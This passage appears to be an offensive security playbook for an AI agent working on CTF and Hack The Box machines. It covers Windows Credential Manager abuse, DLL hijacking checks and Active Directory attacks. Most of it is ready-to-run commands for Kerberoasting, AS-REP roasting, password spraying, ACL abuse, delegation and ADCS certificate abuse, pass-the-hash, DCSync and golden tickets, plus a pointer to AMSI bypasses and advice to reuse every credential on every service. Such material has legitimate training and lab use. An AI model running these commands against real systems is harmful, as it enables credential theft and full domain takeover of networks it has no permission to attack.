# - PATH contains a writable directory (C:\Python27\, etc.)

# Check PATH for writable dirs:
for %p in ("%PATH:;=","%") do @(icacls "%~p" 2>nul | findstr /i "Everyone Users BUILTIN" && echo WRITABLE: %~p)

# Gotcha: the DLL must export the same functions the app expects, or it crashes.
# For simple cases, just export DllMain. For services, use DLL proxying.
# Also: 32-bit app needs 32-bit DLL, 64-bit needs 64-bit. Check with:
# file target.exe (Linux) or dumpbin /headers target.exe (Windows)
```

**16. Windows Credential Manager / Vault**:
```powershell
# Windows stores credentials (web, RDP, SMB) in the Credential Manager vault.
# These can be used with runas /savecred or decrypted via DPAPI.

# List stored credentials:
vaultcmd /listcreds:"Windows Credentials" /all
vaultcmd /listcreds:"Web Credentials" /all
cmdkey /list

# If saved credentials exist for an admin account:
runas /savecred /user:DOMAIN\administrator cmd.exe
runas /savecred /user:administrator "cmd /c type C:\Users\Administrator\Desktop\root.txt > C:\temp\flag.txt"

# Gotcha: runas /savecred only works if the credential was saved with "Remember me"
# or explicitly via cmdkey. The /savecred flag uses existing saved creds; it does NOT
# prompt and then save (that would require /netonly or explicit cmdkey /add).

# Add creds if you know a password (for lateral movement):
cmdkey /add:TARGET_HOST /user:admin /pass:Password123
# Then: runas /savecred /user:admin "\\TARGET_HOST\share\tool.exe"

# WinPEAS and Seatbelt both enumerate Credential Manager automatically:
.\Seatbelt.exe WindowsVault
```

---

## ACTIVE DIRECTORY (domain-joined Windows / HTB AD boxes)

### Recon - map the domain first
```bash
# BloodHound - THE tool for AD privesc path discovery
bloodhound-python -d domain.local -u user -p pass -c all -ns DC_IP
# Import into BloodHound GUI -> "Shortest Paths to Domain Admin"

# NetExec (formerly CrackMapExec) - Swiss army knife:
netexec smb DC_IP -u user -p pass --shares     # enumerate shares
netexec smb DC_IP -u user -p pass --users       # enumerate users
netexec smb DC_IP -u user -p pass --groups      # enumerate groups
netexec ldap DC_IP -u user -p pass -M get-desc-users  # descriptions (passwords in them)
```

### Attack vectors

**1. Kerberoasting** (request TGS tickets for service accounts, crack offline):
```bash
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request -outputfile kerberoast.txt
hashcat -m 13100 kerberoast.txt rockyou.txt     # crack SPN tickets
# Or: netexec ldap DC_IP -u user -p pass --kerberoasting kerberoast.txt
```

**2. AS-REP roasting** (users with pre-auth disabled):
```bash
GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

**3. Password spraying** (careful with lockout):
```bash
# Check lockout policy first:
netexec smb DC_IP -u user -p pass --pass-pol
# Spray:
netexec smb DC_IP -u users.txt -p 'Welcome1!' --no-bruteforce
```

**4. ACL abuse** (BloodHound shows the edges):
```bash
# GenericAll on a user -> reset password or add SPN (then kerberoast):
net rpc password "TargetUser" "NewPass123!" -U 'domain/attacker%pass' -S DC_IP

# GenericWrite on a user -> targeted kerberoasting:
python3 targetedKerberoast.py -u attacker -p pass -d domain.local --dc-ip DC_IP

# WriteDACL -> grant yourself GenericAll, then abuse:
dacledit.py -action write -target 'TargetUser' -principal 'Attacker' -rights FullControl domain/attacker:pass

# ForceChangePassword -> directly reset:
rpcclient DC_IP -U 'domain/attacker%pass' -c 'setuserinfo2 TargetUser 23 NewPass!'

# AddMember -> add yourself to Domain Admins:
net rpc group addmem "Domain Admins" attacker -U 'domain/attacker%pass' -S DC_IP
```

**5. Delegation abuse**:
```bash
# Unconstrained delegation -> capture DC TGT via printer bug:
# (machine with unconstrained delegation receives TGTs from connecting hosts)
SpoolSample.py DC_IP UNCONSTRAINED_HOST    # trigger printerbug
# Capture TGT with Rubeus/krbrelayx, then use it

# Constrained delegation -> S4U (request tickets for any user to allowed SPNs):
getST.py -spn cifs/target.domain.local -impersonate administrator domain.local/svc_account:pass
export KRB5CCNAME=administrator.ccache
psexec.py -k domain.local/administrator@target.domain.local

# Resource-Based Constrained Delegation (RBCD):
# If you can write msDS-AllowedToActOnBehalfOfOtherIdentity on a computer:
rbcd.py -action write -delegate-to TARGET$ -delegate-from ATTACKER$ domain/user:pass
getST.py -spn cifs/TARGET.domain.local -impersonate administrator domain.local/ATTACKER\$:pass
```

**6. ADCS (Active Directory Certificate Services)** - ESC1 through ESC8:
```bash
certipy-ad find -u user@domain.local -p pass -dc-ip DC_IP -vulnerable
# ESC1 (most common): misconfigured template allows any user to request cert as DA:
certipy-ad req -u user@domain.local -p pass -ca CA-NAME -template VulnTemplate -upn administrator@domain.local
certipy-ad auth -pfx administrator.pfx -dc-ip DC_IP
```

**7. Lateral movement + credential harvesting**:
```bash
# Pass-the-hash:
netexec smb TARGET_IP -u administrator -H NTLM_HASH
evil-winrm -i TARGET_IP -u administrator -H NTLM_HASH
psexec.py domain/administrator@TARGET_IP -hashes :NTLM_HASH

# DCSync (need Replicating Directory Changes):
secretsdump.py domain/admin:pass@DC_IP -just-dc-ntlm
# Got krbtgt hash -> Golden Ticket:
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain domain.local administrator
export KRB5CCNAME=administrator.ccache
psexec.py -k domain.local/administrator@DC_IP
```

---

## Research references (HackTricks + cheat sheets)

```
# When a vector is unfamiliar or needs deeper technique detail, fetch from HackTricks.
# These are the definitive per-technique references with exact commands and edge cases.

# Primary references:
# Linux privesc:    https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
# Windows privesc:  https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
# AD attacks:       https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html
# Potato attacks:   https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/index.html
# MSSQL:            https://book.hacktricks.wiki/en/pentesting-web/sql-injection/mssql-injection.html
# DPAPI:            https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.html
# AppLocker bypass: https://book.hacktricks.wiki/en/windows-hardening/authentication-credentials-uac-and-efs/uac-user-account-control.html
# D-Bus:            https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/d-bus-enumeration-and-command-injection-privilege-escalation.html

# Binary/LOLBin references:
# GTFOBins (Linux):  https://gtfobins.github.io/
# LOLBAS (Windows):  https://lolbas-project.github.io/
# WADComs (AD):      https://wadcoms.github.io/
# The Hacker Recipes (AD): https://www.thehacker.recipes/

# AMSI bypass (fresh, rotating):
# https://amsi.fail/

# Exploit databases:
# SearchSploit:      searchsploit <query> (local copy of exploit-db)
# Exploit-DB:        https://www.exploit-db.com/

# Usage pattern for the agent:
# 1. Try the commands in this playbook first (fastest, no network required)
# 2. If the exact technique is not here, use web-fetch on the relevant HackTricks page
# 3. HackTricks has the most comprehensive per-technique documentation with exact commands
# 4. For Linux binaries, always cross-reference GTFOBins (it covers edge cases this playbook skips)
# 5. For Windows LOLBins, always cross-reference LOLBAS
# 6. For AD attack chains, The Hacker Recipes has the best end-to-end walkthroughs
```

---

## Discipline
Enumerate exhaustively, one vector at a time; a box is under-enumerated, not unsolvable.
Config/creds vectors before kernel/OS exploits (safer, more reliable). Reuse EVERY
credential on EVERY service (SSH, SMB, WinRM, RDP, web). Record the winning vector + any
dead end with `ctf-learn record-lesson --category privesc` so the next box starts ahead.
